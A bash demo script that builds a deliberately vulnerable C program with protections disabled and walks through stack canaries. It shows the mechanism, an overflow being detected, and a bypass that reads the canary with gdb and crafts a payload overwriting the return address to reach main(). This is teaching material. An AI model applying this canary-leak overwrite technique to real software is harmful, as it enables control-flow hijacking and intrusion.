#!/bin/bash
# canary_demo.sh -- Stack canary: mechanism, working case, circumvented case.

set -e
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

WORKDIR=$(pwd)/canary_demo
mkdir -p "$WORKDIR"
cp "$SCRIPT_DIR/common/vuln.c" "$WORKDIR/vuln.c"
cp "$SCRIPT_DIR/common/vuln_stdin.c" "$WORKDIR/vuln_leak.c"
cd "$WORKDIR"

gcc -g -O0 -fno-stack-protector -no-pie -z execstack -o vuln_nocanary vuln.c
gcc -g -O0 -fstack-protector-all -no-pie -z execstack -o vuln_canary vuln.c
gcc -g -O0 -fstack-protector-all -no-pie -z execstack -Wno-stringop-overflow -o vuln_leak vuln_leak.c

echo "=============================================="
echo " checksec comparison"
echo "=============================================="
if command -v checksec >/dev/null 2>&1; then
    echo "--- vuln_nocanary ---"
    checksec --file=vuln_nocanary
    echo
    echo "--- vuln_canary ---"
    checksec --file=vuln_canary
else
    echo "checksec not installed -- install with: sudo apt install checksec"
fi
echo

echo "=============================================="
echo " MECHANISM: how the canary is placed and checked"
echo "=============================================="
echo "Disassembly excerpt of vulnerable() in vuln_canary (prologue/epilogue):"
objdump -d vuln_canary | awk '/<vulnerable>:/{flag=1} flag{print} /ret/{if(flag)exit}'
echo

echo "=============================================="
echo " TEST 1 (WORKING CASE): canary PRESENT -- overflow is detected"
echo "=============================================="
echo "Command: ./vuln_canary \$(python3 -c 'print(\"A\"*100)')"
echo "--- Output ---"
set +e
./vuln_canary "$(python3 -c 'print("A"*100)')"
echo "Exit code: $?"
set -e
echo

echo "=============================================="
echo " TEST 1b: canary PRESENT -- short input, no overflow"
echo "=============================================="
echo "Command: ./vuln_canary hello"
./vuln_canary "hello"
echo

echo "=============================================="
echo " TEST 2 (CIRCUMVENTED CASE): canary PRESENT -- leaked value bypasses it"
echo "=============================================="
echo "strcpy() stops at the first null byte, and a terminator canary's value"
echo "always has a null low byte -- so a strcpy payload can't both reproduce"
echo "the canary AND keep writing past it. This uses vuln_leak, which copies"
echo "via read() instead, so null bytes aren't a problem."
echo

if ! command -v gdb >/dev/null 2>&1; then
    echo "gdb not found -- install with: sudo apt install gdb"
    echo "Skipping TEST 2 (requires gdb to read the canary's current value)."
else
    echo "Step 1: read the canary's value directly (stand-in for a leaked value)"
    set +e
    CANARY_OUT=$(gdb -q -batch \
        -ex "break vuln_leak.c:23" \
        -ex "run < /dev/null" \
        -ex "print/x *(unsigned long*)((char*)&buf+64)" \
        ./vuln_leak 2>&1)
    set -e
    echo "$CANARY_OUT" | tail -5
    CANARY_HEX=$(echo "$CANARY_OUT" | grep -oE '\$1 = 0x[0-9a-f]+' | grep -oE '0x[0-9a-f]+')
    echo "Leaked canary value: $CANARY_HEX"
    echo

    echo "Step 2: find a redirect target -- main(), a fixed, known address"
    MAIN_ADDR=$(objdump -d vuln_leak | grep -E '<main>:' | awk '{print $1}')
    echo "main() address: 0x$MAIN_ADDR"
    echo

    if [ -z "$CANARY_HEX" ] || [ -z "$MAIN_ADDR" ]; then
        echo "Could not recover canary value or main() address -- skipping the"
        echo "rest of TEST 2. Inspect the gdb/objdump output above manually."
    else
        echo "Step 3: build payload -- filler + correct canary + filler + main()"
        python3 - "$CANARY_HEX" "$MAIN_ADDR" > leak_payload.bin << 'PYEOF'
import sys, struct
canary = int(sys.argv[1], 16)
main_addr = int(sys.argv[2], 16)
payload = b'A' * 64                      # fill buf
payload += struct.pack("<Q", canary)     # exact canary value -- check passes
payload += b'B' * 8                      # saved frame pointer, don't care
payload += struct.pack("<Q", main_addr)  # redirect return to main()
sys.stdout.buffer.write(payload)
PYEOF
        echo

        echo "Step 4: deliver via stdin and observe the result"
        echo "Command: ./vuln_leak < leak_payload.bin"
        echo "--- Output ---"
        set +e
        ./vuln_leak < leak_payload.bin
        echo "Exit code: $?"
        set -e
        echo
        echo "Expect: 'Function returned normally.' prints TWICE, no smashing"
        echo "message, exit code 0 -- the check passed because the correct"
        echo "canary value was supplied, despite everything above it being"
        echo "overwritten."
    fi
fi
echo

echo "=============================================="
echo " Demo complete."
echo "=============================================="
